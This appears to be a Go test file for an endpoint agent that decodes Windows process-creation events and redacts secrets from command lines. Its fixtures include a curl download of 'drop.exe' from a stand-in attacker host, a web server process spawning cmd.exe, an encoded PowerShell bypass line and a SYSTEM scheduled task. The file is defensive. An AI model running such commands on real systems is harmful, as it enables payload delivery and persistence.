package collectors

import (
	"context"
	"crypto/sha256"
	"encoding/hex"
	"fmt"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"time"

	"zenplus-agent/internal/config"
)

// Security 4688 as Windows Server 2016+ renders it (Microsoft's documented
// field set), with a command line that holds a secret.
const xml4688 = `<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System>
<Provider Name="Microsoft-Windows-Security-Auditing" Guid="{54849625-5478-4994-A5BA-3E3B0328C30D}"/>
<EventID>4688</EventID><Version>2</Version><Level>0</Level><Task>13312</Task>
<TimeCreated SystemTime="2026-12-12T10:00:00.1234567Z"/><EventRecordID>9001</EventRecordID>
<Channel>Security</Channel><Computer>WEB01.corp.example</Computer></System><EventData>
<Data Name="SubjectUserSid">S-1-5-18</Data><Data Name="SubjectUserName">WEB01$</Data>
<Data Name="SubjectDomainName">CORP</Data><Data Name="SubjectLogonId">0x3e7</Data>
<Data Name="NewProcessId">0x1a2c</Data><Data Name="NewProcessName">C:\Windows\System32\cmd.exe</Data>
<Data Name="TokenElevationType">%%1937</Data><Data Name="ProcessId">0x4b0</Data>
<Data Name="CommandLine">cmd.exe /c "C:\inetpub\wwwroot\x.bat" --password=Hunter2 4711 https://u:p@evil.example/a?t=1</Data>
<Data Name="TargetUserSid">S-1-5-21-1-2-3-1105</Data><Data Name="TargetUserName">svc-web</Data>
<Data Name="TargetDomainName">CORP</Data><Data Name="TargetLogonId">0x8f21c</Data>
<Data Name="ParentProcessName">C:\Windows\System32\inetsrv\w3wp.exe</Data>
<Data Name="MandatoryLabel">S-1-16-12288</Data></EventData></Event>`

const xml4689 = `<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System>
<Provider Name="Microsoft-Windows-Security-Auditing"/><EventID>4689</EventID><Level>0</Level>
<TimeCreated SystemTime="2026-12-12T10:00:00.4000000Z"/><EventRecordID>9002</EventRecordID>
<Channel>Security</Channel></System><EventData>
<Data Name="SubjectUserSid">S-1-5-21-1-2-3-1105</Data><Data Name="SubjectUserName">svc-web</Data>
<Data Name="SubjectDomainName">CORP</Data><Data Name="SubjectLogonId">0x8f21c</Data>
<Data Name="Status">0x0</Data><Data Name="ProcessId">0x1a2c</Data>
<Data Name="ProcessName">C:\Windows\System32\cmd.exe</Data></EventData></Event>`

// Synthetic Sysmon event 1 (no Sysmon on the lab VMs): the documented field
// names of Sysmon's ProcessCreate schema.
const xmlSysmon1 = `<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System>
<Provider Name="Microsoft-Windows-Sysmon" Guid="{5770385F-C22A-43E0-BF4C-06F5698FFBD9}"/>
<EventID>1</EventID><Version>5</Version><Level>4</Level>
<TimeCreated SystemTime="2026-12-12T10:00:01.0000000Z"/><EventRecordID>77</EventRecordID>
<Channel>Microsoft-Windows-Sysmon/Operational</Channel><Computer>WEB01</Computer></System><EventData>
<Data Name="RuleName">-</Data><Data Name="UtcTime">2026-12-12 10:00:01.000</Data>
<Data Name="ProcessGuid">{6a1b2c3d-0000-0000-0000-000000000001}</Data><Data Name="ProcessId">6700</Data>
<Data Name="Image">C:\Users\Public\tool.exe</Data><Data Name="FileVersion">-</Data>
<Data Name="CommandLine">tool.exe -pS3cret -token abc123 C:\data\in.txt</Data>
<Data Name="CurrentDirectory">C:\Users\Public\</Data><Data Name="User">CORP\alice</Data>
<Data Name="LogonGuid">{6a1b2c3d-0000-0000-0000-0000000000aa}</Data><Data Name="LogonId">0x55aa</Data>
<Data Name="TerminalSessionId">1</Data><Data Name="IntegrityLevel">Medium</Data>
<Data Name="Hashes">SHA1=0000000000000000000000000000000000000000,MD5=00000000000000000000000000000000,SHA256=ABCDEF0123456789ABCDEF0123456789ABCDEF0123456789ABCDEF0123456789,IMPHASH=00</Data>
<Data Name="ParentProcessGuid">{6a1b2c3d-0000-0000-0000-000000000000}</Data><Data Name="ParentProcessId">4000</Data>
<Data Name="ParentImage">C:\Windows\explorer.exe</Data><Data Name="ParentCommandLine">C:\Windows\Explorer.EXE /secret</Data>
<Data Name="ParentUser">CORP\alice</Data></EventData></Event>`

const xmlSysmon5 = `<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System>
<Provider Name="Microsoft-Windows-Sysmon"/><EventID>5</EventID><Level>4</Level>
<TimeCreated SystemTime="2026-12-12T10:00:02.0000000Z"/><EventRecordID>78</EventRecordID>
<Channel>Microsoft-Windows-Sysmon/Operational</Channel></System><EventData>
<Data Name="UtcTime">2026-12-12 10:00:02.000</Data><Data Name="ProcessGuid">{6a1b2c3d-0000-0000-0000-000000000001}</Data>
<Data Name="ProcessId">6700</Data><Data Name="Image">C:\Users\Public\tool.exe</Data><Data Name="User">CORP\alice</Data>
</EventData></Event>`

func noSecrets(t *testing.T, s string) {
	t.Helper()
	for _, secret := range []string{"Hunter2", "S3cret", "abc123", "4711", "u:p@", "t=1", "/secret", "x.bat"} {
		if strings.Contains(s, secret) {
			t.Fatalf("secret %q survived: %q", secret, s)
		}
	}
}

func TestDecode4688ShapeByDefault(t *testing.T) {
	rec, err := decodeExecEvent(xml4688, execModeShape)
	if err != nil {
		t.Fatal(err)
	}
	want := map[string]any{"source": "security_4688", "action": "start", "pid": uint64(0x1a2c), "parent_pid": uint64(0x4b0),
		"image": `C:\Windows\System32\cmd.exe`, "parent_image": `C:\Windows\System32\inetsrv\w3wp.exe`,
		"user": `CORP\svc-web`, "user_sid": "S-1-5-21-1-2-3-1105", "logon_id": "0x8f21c", "elevation": "full",
		"integrity": "high", "command_line_mode": "shape", "record_id": uint64(9001), "event_id": 4688}
	for k, v := range want {
		if fmt.Sprint(rec[k]) != fmt.Sprint(v) {
			t.Errorf("%s = %v, want %v", k, rec[k], v)
		}
	}
	cl := rec["command_line"].(string)
	noSecrets(t, cl)
	if cl != "cmd.exe [OPTION] [ARG] --password=[REDACTED] [ARG] [ARG]" {
		t.Fatalf("shape = %q", cl)
	}
	sum := sha256.Sum256([]byte("security\x009001\x002026-12-12T10:00:00.1234567Z"))
	if rec["event_uid"] != hex.EncodeToString(sum[:]) {
		t.Fatal("event_uid differs from the detail scheme")
	}
}

func TestDecode4688MaskedNeverKeepsValues(t *testing.T) {
	rec, err := decodeExecEvent(xml4688, execModeMasked)
	if err != nil {
		t.Fatal(err)
	}
	cl := rec["command_line"].(string)
	noSecrets(t, cl)
	if cl != `cmd.exe /c [ARG] --password=[REDACTED] [ARG] [ARG]` || rec["command_line_mode"] != "masked" {
		t.Fatalf("masked = %q", cl)
	}
}

func TestDecodeExitsAndSysmon(t *testing.T) {
	exit, err := decodeExecEvent(xml4689, execModeShape)
	if err != nil || exit["action"] != "exit" || exit["pid"] != uint64(0x1a2c) || exit["exit_status"] != "0x0" || exit["command_line"] != nil {
		t.Fatalf("4689 = %v %v", exit, err)
	}
	start, err := decodeExecEvent(xmlSysmon1, execModeMasked)
	if err != nil {
		t.Fatal(err)
	}
	if start["source"] != "sysmon_1" || start["pid"] != uint64(6700) || start["parent_pid"] != uint64(4000) ||
		start["user"] != `CORP\alice` || start["integrity"] != "medium" || start["hash_source"] != "sysmon" ||
		start["sha256"] != strings.ToLower("ABCDEF0123456789ABCDEF0123456789ABCDEF0123456789ABCDEF0123456789") {
		t.Fatalf("sysmon 1 = %v", start)
	}
	cl := start["command_line"].(string)
	noSecrets(t, cl)
	if cl != `tool.exe [OPTION] [OPTION] [ARG] [ARG]` {
		t.Fatalf("sysmon masked = %q", cl)
	}
	for k := range start {
		if strings.Contains(k, "parent_command") || strings.Contains(k, "directory") {
			t.Fatalf("field %s must not be sent", k)
		}
	}
	end, err := decodeExecEvent(xmlSysmon5, execModeShape)
	if err != nil || end["action"] != "exit" || end["process_guid"] == "" {
		t.Fatalf("sysmon 5 = %v %v", end, err)
	}
	if _, err := decodeExecEvent(strings.Replace(xml4689, "<EventID>4689", "<EventID>4624", 1), execModeShape); err == nil {
		t.Fatal("a non-execution event must be refused")
	}
}

func TestMissingCommandLineIsAbsentNotEmptyShape(t *testing.T) {
	raw := strings.Replace(xml4688, `<Data Name="CommandLine">`, `<Data Name="CommandLineX">`, 1)
	rec, err := decodeExecEvent(raw, execModeMasked)
	if err != nil || rec["command_line_mode"] != "absent" || rec["command_line"] != "" {
		t.Fatalf("rec = %v %v", rec, err)
	}
}

func TestMaskedCommandLines(t *testing.T) {
	cases := []struct{ in, want string }{
		{`powershell.exe -NoProfile -ExecutionPolicy Bypass -EncodedCommand SQBFAFgA`, `powershell.exe -NoProfile -ExecutionPolicy Bypass -EncodedCommand [REDACTED]`},
		{`powershell -enc SQBFAFgA -WindowStyle Hidden`, `powershell.exe -enc [REDACTED] -WindowStyle Hidden`},
		{`mysql.exe -uroot -pS3cret db`, `mysql.exe [OPTION] [OPTION] [ARG]`},
		{`schtasks /create /tn Updater /tr "C:\Temp\u.exe" /ru SYSTEM /rp S3cret`, `schtasks.exe /create /tn [ARG] /tr [ARG] /ru SYSTEM /rp [REDACTED]`},
		{`app.exe API_TOKEN=abc123 MODE=fast`, `app.exe [ARG] [ARG]`},
		{`app.exe --db "Server=x;Password=Hunter2"`, `app.exe [OPTION] [ARG]`},
		{`app.exe --config=C:\app\app.json --client-secret=abc123`, `app.exe --config=[VALUE] [OPTION]`},
		{`app.exe --password=Hunter2 --token abc123`, `app.exe --password=[REDACTED] --token [REDACTED]`},
		{`curl.exe https://evil.example/drop.exe https://u:p@evil.example/x`, `curl.exe [ARG] [ARG]`},
		{`app.exe 4711 123456 /usr/local/x`, `app.exe [ARG] [ARG] [ARG]`},
		{`app.exe "unterminated`, `app.exe [UNPARSEABLE]`},
		{"app.exe a\x01b", `app.exe [UNPARSEABLE]`},
		{"app.exe \xff", `app.exe [UNPARSEABLE]`},
		{`app.exe ` + strings.Repeat("A", execMaxCommandLineInput), `app.exe [UNPARSEABLE]`},
	}
	for _, c := range cases {
		image := `C:\x\` + strings.Fields(c.want)[0]
		if got := safeExecCommandLine(image, c.in, execModeMasked); got != c.want {
			t.Errorf("masked(%q) = %q, want %q", c.in, got, c.want)
		}
		got := safeExecCommandLine(image, c.in, execModeShape)
		for _, secret := range []string{"S3cret", "abc123", "Hunter2", "4711", "SQBFAFgA", "u:p@", "Updater", "evil.example", "Temp"} {
			if strings.Contains(got, secret) {
				t.Errorf("shape(%q) leaked %q: %q", c.in, secret, got)
			}
		}
	}
}

// Synthetic markers in every argument position and shape: no marker may
// survive either mode.
func TestNoMarkerSurvivesEitherMode(t *testing.T) {
	const m = "ZPMARK"
	lines := []string{
		`app.exe ` + m + `1`,
		`app.exe "C:\` + m + `\x.dll"`,
		`app.exe \\srv\` + m + `\share`,
		`app.exe https://` + m + `.example/p`,
		`app.exe ftp://` + m + `/x`,
		`app.exe -` + m + ` /` + m + ` --` + m + `=v`,
		`app.exe --password` + m + `=x --x-` + m + `-secret=y`,
		`app.exe --config=` + m + ` /tn ` + m + ` -ExecutionPolicy ` + m,
		`app.exe -p` + m + ` -u` + m + ` -e ` + m,
		`app.exe ` + m + `=1 KEY=` + m,
		`app.exe @` + m + `.rsp`,
		`app.exe "` + m + ` with spaces" ` + m + `\"quoted`,
		`app.exe ` + m + `:` + m,
		`app.exe /c "` + m + ` & ` + m + `"`,
		`app.exe -Command "Invoke-` + m + `"`,
	}
	for _, line := range lines {
		for _, mode := range []string{execModeShape, execModeMasked} {
			got := safeExecCommandLine(`C:\x\app.exe`, line, mode)
			if strings.Contains(strings.ToUpper(got), m) {
				t.Errorf("%s(%q) kept the marker: %q", mode, line, got)
			}
		}
	}
	// The image path itself is a separate field, never part of the line.
	if got := safeExecCommandLine(`C:\`+m+`\app.exe`, "app.exe", execModeMasked); got != "app.exe" {
		t.Fatalf("image = %q", got)
	}
}

func TestSplitWindowsCommandLine(t *testing.T) {
	cases := map[string][]string{
		`a b  c`:                      {"a", "b", "c"},
		`"a b" c`:                     {"a b", "c"},
		`a\\\"b`:                      {`a\"b`},
		`a\\\\"b c"`:                  {`a\\b c`},
		`C:\dir\ "x y"`:               {`C:\dir\`, "x y"},
		`a ""`:                        {"a", ""},
		"\ta\t":                       {"a"},
		`a\b`:                         {`a\b`},
		`"C:\Program Files\x.exe" -q`: {`C:\Program Files\x.exe`, "-q"},
	}
	for in, want := range cases {
		got, ok := splitWindowsCommandLine(in)
		if !ok || strings.Join(got, "|") != strings.Join(want, "|") {
			t.Errorf("split(%q) = %q %v, want %q", in, got, ok, want)
		}
	}
}

func TestExecQueriesHaveOwnKeysAndSources(t *testing.T) {
	q := execQueries(config.ProcessExecConfig{Enabled: true})
	if len(q) != 2 || q[0].Channel != "Security" || q[1].Channel != sysmonChannel || !q[0].NoMessage {
		t.Fatalf("queries = %+v", q)
	}
	if q[0].XPath != "*[System[(EventID=4688)]]" || !isExecKey(q[0].Key) || q[0].Key == q[1].Key {
		t.Fatalf("query = %+v", q[0])
	}
	withExits := execQueries(config.ProcessExecConfig{Enabled: true, Sources: []string{"security_4688"}, Exits: true})
	if len(withExits) != 1 || withExits[0].XPath != "*[System[(EventID=4688 or EventID=4689)]]" || withExits[0].Key == q[0].Key {
		t.Fatalf("exits = %+v", withExits)
	}
	if len(execQueries(config.ProcessExecConfig{Enabled: true, Sources: []string{"bogus"}})) != 0 {
		t.Fatal("unknown sources must be ignored")
	}
}

func TestCollectProcessExecBudgetsHashesAndSysmonAbsence(t *testing.T) {
	dir := t.TempDir()
	image := filepath.Join(dir, "cmd.exe")
	if err := os.WriteFile(image, []byte("binary"), 0o600); err != nil {
		t.Fatal(err)
	}
	raw := strings.ReplaceAll(xml4688, `C:\Windows\System32\cmd.exe`, image)
	original := readDetailedEvents
	defer func() { readDetailedEvents = original }()
	readDetailedEvents = func(_ context.Context, q detailQuery, cursor string, limit, _ int) (detailRead, error) {
		if q.Channel == sysmonChannel {
			return detailRead{}, channelNotFound(q.Channel)
		}
		if cursor != "" {
			t.Fatalf("cursor %q", cursor)
		}
		events := []detailEvent{
			{Raw: raw, Bookmark: "b1"},
			{Raw: raw, Bookmark: "b2"}, // the same event again: counted once
			{Raw: "<not xml", Bookmark: "b3"},
		}
		return detailRead{Events: events}, nil
	}
	r := Result{Inventory: map[string]any{}, Errors: map[string]string{}}
	cfg := config.ProcessExecConfig{Enabled: true, Hash: true}
	collectProcessExec(context.Background(), cfg, map[string]string{"evt": "kept"}, 0, &r)
	if len(r.Metrics) != 1 || r.Metrics[0].Kind != "process_exec" {
		t.Fatalf("metrics = %v", r.Metrics)
	}
	d := r.Metrics[0].Data
	want := sha256.Sum256([]byte("binary"))
	if d["sha256"] != hex.EncodeToString(want[:]) || d["hash_status"] != "ok" || d["hash_source"] != "agent" {
		t.Fatalf("hash = %v", d)
	}
	if len(r.Errors) != 0 {
		t.Fatalf("Sysmon absence is not an error: %v", r.Errors)
	}
	keys := execQueries(cfg)
	if r.EventCursors[keys[0].Key] != "b3" || r.EventCursors["evt"] != "" || len(r.EventCursors) != 1 {
		t.Fatalf("cursors = %v", r.EventCursors)
	}
	status := r.Inventory["process_execution"].(map[string]any)["sources"].([]map[string]any)
	if status[0]["undecodable"] != 1 || status[1]["state"] != "absent" {
		t.Fatalf("status = %v", status)
	}
	wantSig := "not_checked"
	if runtime.GOOS == "windows" {
		wantSig = "unsigned"
	}
	if d["signature"] != wantSig {
		t.Fatalf("signature = %v on %s, want %s", d["signature"], runtime.GOOS, wantSig)
	}
	// A gone image is "unavailable", never blank; a cached image needs no
	// budget; a link is never followed.
	budget := int64(execHashBudget)
	if sum, st, _ := execImageFacts(filepath.Join(dir, "gone.exe"), true, true, &budget); sum != "" || st != "unavailable" {
		t.Fatalf("gone = %q %q", sum, st)
	}
	budget = 1
	if _, st, _ := execImageFacts(filepath.Join(dir, "cmd.exe"), true, true, &budget); st != "ok" {
		t.Fatalf("a cached hash needs no budget: %q", st)
	}
	other := filepath.Join(dir, "other.exe")
	_ = os.WriteFile(other, []byte("more bytes"), 0o600)
	if _, st, _ := execImageFacts(other, true, true, &budget); st != "budget" {
		t.Fatalf("over budget = %q", st)
	}
	link := filepath.Join(dir, "link.exe")
	if err := os.Symlink(other, link); err == nil {
		budget = execHashBudget
		if sum, st, _ := execImageFacts(link, true, true, &budget); sum != "" || st == "ok" {
			t.Fatalf("a symbolic link must not be read: %q %q", sum, st)
		}
	}
	r = Result{Inventory: map[string]any{}, Errors: map[string]string{}}
	collectProcessExec(context.Background(), config.ProcessExecConfig{Enabled: true, Sources: []string{"security_4688"}}, nil, 0, &r)
	if r.Metrics[0].Data["hash_status"] != "disabled" || r.Metrics[0].Data["signature"] != "disabled" {
		t.Fatalf("hash off = %v", r.Metrics[0].Data)
	}
}

func TestSecurityChannelErrorIsACollectionError(t *testing.T) {
	original := readDetailedEvents
	defer func() { readDetailedEvents = original }()
	readDetailedEvents = func(_ context.Context, q detailQuery, _ string, _, _ int) (detailRead, error) {
		return detailRead{}, fmt.Errorf("access denied")
	}
	r := Result{Inventory: map[string]any{}, Errors: map[string]string{}}
	collectProcessExec(context.Background(), config.ProcessExecConfig{Enabled: true, Sources: []string{"security_4688"}}, nil, 0, &r)
	if r.Errors["process_exec:security_4688"] == "" {
		t.Fatalf("errors = %v", r.Errors)
	}
}

func TestImagePathGuard(t *testing.T) {
	allowed := []string{`C:\Windows\System32\cmd.exe`, `d:\apps\x y\tool.exe`, `C:\a\b.c.d\e`}
	refused := []string{
		`\\server\share\x.exe`, `\\?\C:\x.exe`, `\\.\PhysicalDrive0`, `\\?\UNC\srv\x.exe`, `\??\C:\x.exe`,
		`\Device\HarddiskVolume1\x.exe`, `C:\x.exe:hidden`, `C:\x.exe::$DATA`, `C:\dir\..\x.exe`, `C:\.\x.exe`,
		`C:\dir.\x.exe`, `C:\dir \x.exe`, `C:\x.exe.`, `C:\a\\b.exe`, `C:x.exe`, `x.exe`, `C:/x.exe`,
		`C:\x*.exe`, `C:\x?.exe`, "C:\\x\x01.exe", `/usr/bin/x`, ``, `1:\x.exe`,
	}
	for _, p := range allowed {
		if !execImagePathAllowed(p) {
			t.Errorf("refused %q", p)
		}
	}
	for _, p := range refused {
		if execImagePathAllowed(p) {
			t.Errorf("allowed %q", p)
		}
	}
}

func TestSignatureStatus(t *testing.T) {
	for hr, want := range map[uint32]string{0: "signed", 0x800B0100: "unsigned", 0x80096010: "invalid",
		0x800B0101: "untrusted", 0x800B010C: "untrusted", 0x80004005: "error"} {
		if got := signatureStatus(hr); got != want {
			t.Errorf("0x%08X = %q, want %q", hr, got, want)
		}
	}
}

// A file replaced by another of equal size and modification time is hashed
// again (Codex, 5063801: both Windows machines served the stale hash).
func TestImageHashCacheFollowsFileIdentity(t *testing.T) {
	dir := t.TempDir()
	p := filepath.Join(dir, "tool.exe")
	stamp := time.Date(2026, 1, 2, 3, 4, 5, 0, time.UTC)
	write := func(path, body string) {
		t.Helper()
		if err := os.WriteFile(path, []byte(body), 0o600); err != nil {
			t.Fatal(err)
		}
		if err := os.Chtimes(path, stamp, stamp); err != nil {
			t.Fatal(err)
		}
	}
	facts := func(useCache bool) string {
		t.Helper()
		budget := int64(execHashBudget)
		sum, st, _ := execImageFacts(p, true, useCache, &budget)
		if st != "ok" {
			t.Fatalf("status %q", st)
		}
		return sum
	}
	write(p, "AAAAAAAA")
	first := facts(true)
	// Replaced by rename (a new file ID), same size and time.
	write(p+".new", "BBBBBBBB")
	if err := os.Rename(p+".new", p); err != nil {
		t.Fatal(err)
	}
	second := facts(true)
	if second == first {
		t.Fatal("a replaced file kept its old hash")
	}
	// Rewritten in place (same file ID), same size and time: the change time moves.
	time.Sleep(20 * time.Millisecond)
	write(p, "CCCCCCCC")
	third := facts(true)
	if third == second {
		t.Fatal("a file rewritten in place kept its old hash")
	}
	// An assessment never uses the cache: it reads (and spends budget) every time.
	budget := int64(execHashBudget)
	if _, st, _ := execImageFacts(p, true, false, &budget); st != "ok" || budget != execHashBudget-8 {
		t.Fatalf("assessment read: %q, budget left %d", st, budget)
	}
}

func TestDecodeAccountFallsBackToTheSID(t *testing.T) {
	ev := func(fields string) map[string]any {
		t.Helper()
		x := `<Event><System><EventID>4688</EventID><TimeCreated SystemTime="2026-12-12T08:00:00.0000000Z"/>` +
			`<EventRecordID>7</EventRecordID><Channel>Security</Channel></System><EventData>` +
			`<Data Name="NewProcessId">0x10</Data><Data Name="ProcessId">0x4</Data>` +
			`<Data Name="NewProcessName">C:\Windows\System32\cmd.exe</Data>` + fields + `</EventData></Event>`
		rec, err := decodeExecEvent(x, "shape")
		if err != nil {
			t.Fatal(err)
		}
		return rec
	}
	// Only a SID, names "-": the SID is kept, the account left blank (the
	// appliance shows the SID in its place).
	rec := ev(`<Data Name="SubjectUserSid">S-1-5-21-1-2-3-1001</Data><Data Name="SubjectUserName">-</Data>` +
		`<Data Name="SubjectDomainName">-</Data><Data Name="TargetUserSid">S-1-0-0</Data><Data Name="TargetUserName">-</Data>`)
	if rec["user"] != "" || rec["user_sid"] != "S-1-5-21-1-2-3-1001" {
		t.Fatalf("subject SID only: %q %q", rec["user"], rec["user_sid"])
	}
	// A target SID without a name is the new process's account, not the creator.
	rec = ev(`<Data Name="SubjectUserSid">S-1-5-18</Data><Data Name="SubjectUserName">HOST$</Data>` +
		`<Data Name="SubjectDomainName">CORP</Data><Data Name="TargetUserSid">S-1-5-21-9-9-9-500</Data><Data Name="TargetUserName">-</Data>`)
	if rec["user"] != "" || rec["user_sid"] != "S-1-5-21-9-9-9-500" {
		t.Fatalf("target SID only: %q %q", rec["user"], rec["user_sid"])
	}
	rec = ev(`<Data Name="SubjectUserSid">S-1-5-18</Data><Data Name="SubjectUserName">HOST$</Data>` +
		`<Data Name="SubjectDomainName">CORP</Data><Data Name="TargetUserSid">S-1-0-0</Data><Data Name="TargetUserName">-</Data>`)
	if rec["user"] != `CORP\HOST$` || rec["user_sid"] != "S-1-5-18" {
		t.Fatalf("subject: %q %q", rec["user"], rec["user_sid"])
	}
}
